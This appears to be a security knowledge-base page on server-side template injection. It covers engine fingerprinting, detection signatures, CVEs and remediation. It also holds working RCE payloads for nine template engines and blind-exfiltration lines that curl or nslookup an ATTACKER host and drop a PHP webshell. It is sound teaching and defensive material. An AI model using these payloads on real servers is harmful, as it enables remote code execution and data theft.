# Server-Side Template Injection (SSTI)

Server-side template injection is what happens when an application builds a template out of user input instead of feeding user input *to* a template, handing the attacker a compiler that runs on the server.

> [!warning] Authorised use only
> Confirmed SSTI usually means remote code execution. Every technique linked from this hub executes attacker-controlled expressions — and often operating-system commands — on a live server. Test only systems you own or have explicit written authorisation to test, and prefer a harmless proof (`id`, `hostname`, an out-of-band DNS callback) over an interactive shell on a production or graded host.

---

## Overview

**Server-Side Template Injection** occurs when user input is embedded directly into a server-side template that is then **rendered (compiled and executed) by the template engine**, rather than passed in as a data parameter. The engine treats attacker input as template *source code*, allowing access to engine objects, internal variables, and frequently **arbitrary code execution (RCE)** on the server.

```python
# VULNERABLE (Jinja2 / Flask): user input concatenated INTO the template string
from flask import request, render_template_string
name = request.args.get("name")
render_template_string("Hello " + name)        # input becomes template code

# SAFE: input passed as a context variable, template is a fixed string
render_template_string("Hello {{ name }}", name=name)
```

The distinction is architectural, not syntactic. A template is a *program*; binding `name` as data means the program is fixed and the data is inert. Concatenating `name` into the source means the user is writing part of the program.

MITRE classifies this as **[CWE-1336: Improper Neutralization of Special Elements Used in a Template Engine](https://cwe.mitre.org/data/definitions/1336.html)** — *"The product uses a template engine to insert or process externally-influenced input, but it does not neutralize or incorrectly neutralizes special elements or syntax that can be interpreted as template expressions or other code directives when processed by the engine."* CWE-1336 is a child of CWE-94 (Code Injection), which is the right mental model: SSTI is code injection whose compiler happens to be a template engine.

The class arrives through two very different doors:

- **Accidental** — a developer concatenates input into a template string, usually in an error page, a search-results heading, a notification e-mail, or a generated PDF. This is a bug.
- **By design** — a CMS or marketing platform lets users author templates for e-mail bodies, invoice layouts, or custom blocks. This is a feature, and the only control available is a sandbox. See [[SSTI-Sandbox-Escapes]].

### SSTI vs XSS

Both stem from unsanitized input, but they execute in fundamentally different places:

| | XSS | SSTI |
|---|---|---|
| Executes | In the victim's **browser** (client-side) | On the **server** (template engine) |
| Language | HTML/JavaScript | Template DSL (Jinja2, Twig, …) often reaching the host language (Python/Java/PHP/Ruby) |
| Impact | Session theft, client compromise | RCE, file read, internal SSRF, full server compromise |
| Probe | `<script>alert(1)</script>` | `{{7*7}}` returning `49` (server evaluates the expression) |

A key tell: with XSS the literal payload string is reflected; with SSTI the expression is **evaluated** before reflection (`{{7*7}}` → `49`, not `{{7*7}}`). Fetching the page with `curl` settles it — if the raw body already contains `49`, the evaluation happened on the server. If the raw body still contains `{{7*7}}` and only the browser renders `49`, you have *client-side* template injection instead, which belongs with [[Cross-Site-Scripting(XSS)]].

---

## The template-engine landscape

Which engine you are facing dictates everything downstream: the delimiter you probe with, the object graph you traverse, and whether a sandbox is even in play.

| Engine | Language | Commonly behind | Output delimiter | Note |
|---|---|---|---|---|
| Jinja2 | Python | Flask, Django (jinja2 backend), Ansible, SaltStack | `{{ }}` | [[SSTI-in-Jinja2]] |
| Twig | PHP | Symfony, Drupal 8+, Craft, Grav, Shopware | `{{ }}` | [[SSTI-in-Twig]] |
| Smarty | PHP | Legacy PHP apps, PrestaShop, XOOPS | `{ }` | [[SSTI-in-Smarty]] |
| Freemarker | Java | Spring, Alfresco, Liferay, Struts integrations | `${ }` | [[SSTI-in-Freemarker]] |
| Velocity | Java | Confluence-era Atlassian, Jenkins, Struts | `$var` / `#set` | [[SSTI-in-Velocity]] |
| Thymeleaf | Java | Spring Boot | `${ }`, `*{ }`, `#{ }`, `[[ ]]` | [[SSTI-in-Thymeleaf]] |
| ERB | Ruby | Rails, Puppet, Chef | `<%= %>` | [[SSTI-in-ERB]] |
| Handlebars | Node.js | Express, Ghost, many SPAs' server side | `{{ }}` (logic-less) | [[SSTI-in-Handlebars]] |
| Nunjucks | Node.js | Express, Eleventy | `{{ }}` | covered in [[Detecting-SSTI]] |

Two structural facts drive the whole methodology:

1. **Delimiters overlap.** Jinja2, Twig, Nunjucks, and Handlebars all use `{{ }}`; Freemarker and Thymeleaf both use `${ }`. A single successful probe narrows the field to a handful of engines and identifies none of them.
2. **Host language decides the gadget.** Once the engine is known, exploitation is a walk through *that language's* object graph — Python's `__globals__`, PHP's callable strings, Java's `Runtime.getRuntime()`. There is no cross-engine payload.

---

## Engine identification at a glance

```text
Does {{7*7}} render 49?
├── YES
│   ├── {{7*'7'}} == 7777777  -> Jinja2 (Python)
│   ├── {{7*'7'}} == 49       -> Twig (PHP)
│   └── neither / {%...%}     -> Nunjucks / Handlebars / Smarty3
└── NO (try ${...} / <%= %> / #{})
    ├── ${7*7} == 49
    │   ├── ${"z".join("ab")} works / freemarker errors -> Freemarker (Java)
    │   ├── #set($x=7*7) syntax accepted               -> Velocity (Java)
    │   └── *{7*7} / #{7*7} also fire                  -> Thymeleaf (Java/Spring)
    ├── <%= 7*7 %> == 49        -> ERB (Ruby) / EJS (Node) / JSP
    └── {7*7} == 49             -> Smarty (PHP)
```

Engine-specific error messages (stack traces) are the fastest fingerprint — grep the raw response for `jinja2`, `twig`, `freemarker`, `velocity`, `smarty`, `org.thymeleaf`, `nunjucks`, and `erb`.

This is the compressed form. **[[Detecting-SSTI]]** carries the full methodology: the polyglot probe and what each of its bytes targets, the complete math-probe corpus across all eight delimiter families, the plaintext-vs-code-context distinction, per-branch confirmation probes, the error-fingerprint table, blind and second-order detection, and automation with SSTImap.

---

## Notes in this folder

| Note | What it covers |
|---|---|
| [[Detecting-SSTI]] | The detect → identify → exploit methodology: polyglot probe, math probes across every delimiter family, plaintext vs code context, the string-multiplication disambiguator, the identification decision flow in depth, error fingerprints, blind/OOB detection, Error-Based and Boolean-Error-Based blind detection ("Successful Errors"), and SSTImap automation. |
| [[SSTI-in-Jinja2]] | Python. Flask/Ansible sinks, the `lipsum`/`cycler`/`joiner`/`namespace` globals shortcut, the `__mro__` subclass walk, Flask `config`/`request` chains, `\|attr()` and hex-escape filter bypasses, Python 2 vs 3 differences. |
| [[SSTI-in-Twig]] | PHP. Symfony/Drupal sinks, the Twig 1.x `_self.env` undefined-filter callback, the `\|filter('system')` PHP-callable gadgets added in 2.10.0, `source()` file read, and the version boundaries that decide which gadget works. |
| [[SSTI-in-Freemarker]] | Java. The `freemarker.template.utility.Execute` and `ObjectConstructor` chains and `TemplateClassResolver` hardening. |
| [[SSTI-in-Velocity]] | Java. `#set` directives walking to `java.lang.Runtime`, and `SecureUberspector`. |
| [[SSTI-in-Thymeleaf]] | Java/Spring. Spring EL injection via `${T(java.lang.Runtime)}`, fragment-selector injection, and preprocessing. |
| [[SSTI-in-Smarty]] | PHP. `{$smarty.version}` fingerprinting, the legacy `{php}` tag, and static-method abuse on modern sandboxed Smarty. |
| [[SSTI-in-ERB]] | Ruby. `<%= %>` reaching backticks, `system`, `IO.popen`, and `Open3`. |
| [[SSTI-in-Handlebars]] | Node.js. Why a logic-less engine is still exploitable, via the prototype/constructor chain to `child_process`. |
| [[SSTI-Sandbox-Escapes]] | What to do when `SandboxedEnvironment`, Twig's `SecurityPolicy`, or a restrictive `TemplateClassResolver` blocks every published gadget. |
| [[SSTI-Tooling]] | SSTImap and tplmap end to end — detection, engine forcing, `--os-shell`, file upload/download, and reverse shells. |

---

## Blind and second-order SSTI

Not every SSTI reflects. When the input lands in an e-mail template, a generated PDF, an asynchronous job, or an admin-only dashboard, confirm and exfiltrate out of band:

```jinja2
{# Time-based confirmation — scale the iteration count to the target's hardware #}
{% for i in range(150000000) %}{% endfor %}

{# OOB / interactive callbacks #}
{{cycler.__init__.__globals__.os.popen('curl http://ATTACKER/$(id|base64)').read()}}
{{cycler.__init__.__globals__.os.popen('nslookup `whoami`.ATTACKER.oast.site').read()}}

{# Blind file write to a known web path, then trigger it #}
{{cycler.__init__.__globals__.os.popen('echo PD9waHAg... | base64 -d > /var/www/html/s.php').read()}}
```

For Freemarker and Velocity, the blind equivalent is redirecting command output to a web-reachable file, or invoking `ProcessBuilder` with a DNS/HTTP callback. DNS is the most reliable channel in either case, because egress DNS is permitted far more often than arbitrary outbound HTTP.

Second-order sinks need the render triggered deliberately: store a distinctive marker such as `{{1337*1337}}`, request the password reset / place the order / export the report, then grep the resulting artefact for `1790569`.

A further pair of techniques targets exactly the case where neither rendered output nor a distinguishable timing signal is available: **Error-Based SSTI** reflects command output through the engine's own error message (analogous to SQLi's `CONVERT(INT, …)` trick), and **Boolean Error-Based Blind SSTI** uses `1/(OUTPUT)` — truthy coerces silently, falsy throws a division-by-zero error — as a true/false oracle. Both stay strictly within expression-context payloads (no statements, no ternaries) so they survive parsers that reject anything beyond a bare expression. See [[Detecting-SSTI]] for the full per-engine payload table and worked case studies (expr-eval CVE-2025-13204, JSONPath Plus CVE-2025-1302, Twig CVE-2022-23614).

---

## Per-engine payload quick reference

| Engine | Language | Detect | Confirm RCE |
|---|---|---|---|
| Jinja2 | Python | `{{7*7}}`=49, `{{7*'7'}}`=7777777 | `{{cycler.__init__.__globals__.os.popen('id').read()}}` |
| Twig | PHP | `{{7*7}}`=49, `{{7*'7'}}`=49, `{{_self}}` | `{{['id']\|filter('system')}}` / `_self.env.registerUndefinedFilterCallback("system")` |
| Freemarker | Java | `${7*7}`=49 | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| Velocity | Java | `#set($x=7*7)$x`=49 | `$e.getClass().forName("java.lang.Runtime")...exec("id")` |
| Smarty | PHP | `{7*7}`=49, `{$smarty.version}` | `{system('id')}` / `{php}system('id');{/php}` |
| ERB | Ruby | `<%= 7*7 %>`=49 | `` <%= `id` %> `` / `<%= system("id") %>` |
| Handlebars | Node | `{{7*7}}` (literal) | constructor/`child_process` prototype chain |
| Thymeleaf | Java/Spring | `${7*7}`, `*{7*7}` | `${T(java.lang.Runtime).getRuntime().exec('id')}` |
| Nunjucks | Node | `{{7*7}}`=49 | `{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}` |

Each row is a starting point, not a finished exploit — follow the engine's note for version differences, sandbox behaviour, and filter bypasses.

---

## Real-world examples

Two publicly documented, independently verifiable cases show the severity range of the class.

| CVE | Product | NVD description | CVSS v3.1 | Published |
|---|---|---|---|---|
| [CVE-2022-22954](https://nvd.nist.gov/vuln/detail/CVE-2022-22954) | VMware Workspace ONE Access and Identity Manager | *"…contain a remote code execution vulnerability due to server-side template injection. A malicious actor with network access can trigger a server-side template injection that may result in remote code execution."* | 9.8 Critical — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` | 11 April 2022 |
| [CVE-2023-22527](https://nvd.nist.gov/vuln/detail/CVE-2023-22527) | Confluence Data Center and Server | *"A template injection vulnerability on older versions of Confluence Data Center and Server allows an unauthenticated attacker to achieve RCE on an affected instance."* | 9.8 Critical — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` | 16 January 2024 |

Both are unauthenticated, network-reachable, and rated 9.8. NVD assigns CVE-2022-22954 to CWE-94 and CVE-2023-22527 to CWE-74 rather than to CWE-1336 — a reminder that CWE mappings in advisories often sit at a different abstraction level than the attack chain described in write-ups, and that mapping should be cited as advisory data rather than as analysis of the exploit itself.

---

## Impact

| Outcome | How SSTI reaches it | Typical severity |
|---|---|---|
| Remote code execution | Object-graph walk to the host language's exec primitive | Critical |
| Arbitrary file read | `open()`/`source()`/`?new()` file utilities reached through the same graph | High |
| Arbitrary file write, webshell, persistence | Command execution redirected into the document root | Critical |
| Secret and configuration disclosure | Framework globals (`{{config}}`, `{{ dump(_context) }}`, `{{ app.request.server.all }}`) | High — often enables session forgery |
| Authentication bypass | Leaked signing key used to forge session cookies or tokens | High |
| Internal network access | The renderer issuing attacker-chosen outbound requests; see [[Server-Side-Request-Forgery]] | Medium–High |
| Cloud credential theft | RCE or SSRF from the renderer to the instance metadata service; see [[SSRF-to-Cloud-Metadata]] | Critical |
| Denial of service | Unbounded loops or allocations inside a rendered expression | Medium |

---

## Detection

The full offensive methodology lives in [[Detecting-SSTI]]; the defensive summary is:

- **Alert on template-engine stack traces and parse errors in logs** — `TemplateSyntaxError`, `Twig\Error\SyntaxError`, `freemarker.core.ParseException`, `ParseErrorException`, `TemplateProcessingException`, `SmartyCompilerException`. Any of these means user input reached a template compiler, which should never happen in a correctly written application.
- **Match the probe corpus in request data** — `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}`, `*{7*7}`, `@(7*7)`, `{7*7}`, and the polyglot `${{<%[%'"}}%\`. These strings have no legitimate use in user-submitted text.
- **Match gadget tokens**, which are far more specific than the probes — `__class__`, `__globals__`, `__subclasses__`, `__import__`, `lipsum`, `cycler`, `_self.env`, `registerUndefinedFilterCallback`, `freemarker.template.utility.Execute`, `T(java.lang.Runtime)`, `$smarty.version`, `{php}` — and their hex-escaped forms (`\x5f\x5f`).
- **Alert on sandbox violations** — `jinja2.sandbox.SecurityError` and `Twig\Sandbox\SecurityError` are the highest-fidelity SSTI signals in existence; a benign user never triggers one.
- **Monitor for unexpected child processes** (`sh`, `popen`, `ProcessBuilder`, `curl`, `nslookup`) spawned by the web application, and for outbound OOB DNS/HTTP from the rendering tier.
- **Grep the codebase**, which is cheaper than all of the above: `render_template_string`, `Template(` with a non-literal argument, `createTemplate(`, `template_from_string`, and any `+`, `%`, `.format()`, f-string, or interpolation building a template argument.

---

## Remediation

- **Never** concatenate user input into a template string. Pass input only as **bound context data** (`render_template("t.html", name=name)`), never as the template source. This single change eliminates the entire class.
- Prefer **logic-less templates** (Mustache, plain Handlebars without helpers) that cannot evaluate arbitrary expressions.
- If dynamic templates from users are a hard requirement, render them inside a **locked-down sandbox**:
  - Jinja2: `SandboxedEnvironment` / `ImmutableSandboxedEnvironment` (note: not bulletproof — many escapes exist; combine with input validation).
  - Twig: enable the sandbox with a strict `SecurityPolicy` allow-list for tags, filters, functions, methods, and properties; explicitly exclude `filter`, `map`, `reduce`, `sort`, `constant`, `source`, `include`, `dump`, and `attribute`.
  - Freemarker: configure a restrictive `TemplateClassResolver` (`SAFER_RESOLVER` / `ALLOWS_NOTHING_RESOLVER`) to block `?new` and class loading.
  - Velocity: use `SecureUberspector` and disable introspection of dangerous classes.
- **Keep secrets out of the template context** so that a successful probe yields configuration noise rather than signing keys and API tokens.
- **Suppress stack traces in production.** Engine identification depends on the engine name reaching the attacker; generic error pages plus server-side logging removes the fastest fingerprinting channel.
- Run the rendering process **least-privileged** and **network-segmented** to limit RCE blast radius — a dedicated UID, a read-only document root, no egress except to declared dependencies, and no reachability to the cloud instance-metadata service.
- Validate/allow-list input where templates must accept user values; reject template metacharacters (`{{ }}`, `${ }`, `<% %>`, `#{ }`). Treat this as a detection signal and a defence-in-depth layer, **never** as the primary control — delimiter blocklists are trivially bypassed via code contexts, alternative delimiter families, and encoding.
- **Patch the engine.** Twig's sandbox alone has had real security fixes (3.3.8 and 3.4.3); an unpatched engine means a sandbox with published escapes.

---

## References

- [PortSwigger — Server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
- [PortSwigger Research — Server-Side Template Injection: RCE for the modern webapp (James Kettle)](https://portswigger.net/research/server-side-template-injection)
- [OWASP Web Security Testing Guide — Testing for Server-Side Template Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/18-Testing_for_Server-side_Template_Injection)
- [CWE-1336: Improper Neutralization of Special Elements Used in a Template Engine](https://cwe.mitre.org/data/definitions/1336.html)
- [CWE-94: Improper Control of Generation of Code ('Code Injection')](https://cwe.mitre.org/data/definitions/94.html)
- [PayloadsAllTheThings — Server Side Template Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)
- [tplmap](https://github.com/epinna/tplmap)
- [SSTImap](https://github.com/vladko312/SSTImap)
- [NVD — CVE-2022-22954](https://nvd.nist.gov/vuln/detail/CVE-2022-22954)
- [NVD — CVE-2023-22527](https://nvd.nist.gov/vuln/detail/CVE-2023-22527)

---

## Related

- [[Detecting-SSTI]] — the detect-and-fingerprint methodology every note in this folder depends on.
- [[SSTI-in-Jinja2]] — the Python branch, and the most commonly encountered SSTI in the wild.
- [[SSTI-in-Twig]] — the PHP branch that shares Jinja2's delimiters.
- [[SSTI-Sandbox-Escapes]] — the cross-engine treatment of sandboxed template rendering.
- [[SSTI-Tooling]] — SSTImap and tplmap for automated detection and exploitation.
- [[Cross-Site-Scripting(XSS)]] — the client-side sibling that SSTI is most often confused with during triage.
- [[Server-Side-Request-Forgery]] — a frequent pivot once the renderer can be made to issue outbound requests.
- [[SSRF-to-Cloud-Metadata]] — where that pivot leads on a cloud-hosted target.
- [[Code-Injection]] — the parent class under CWE-94.
- [[OS-Command-Injection]] — the same shell, reached without a template engine in the path.
- [[Serialization-and-Templating/Insecure-Deserialization/Insecure-Deserialization|Insecure Deserialization]] — the other major "untrusted input becomes executable structure" class in this module.
- [[JNDI-Injection-and-Log4Shell]] — expression evaluation in a Java logging path, structurally the same mistake.
- [[Burp-Suite]] — intercepting, encoding, and replaying every probe and payload on this page.
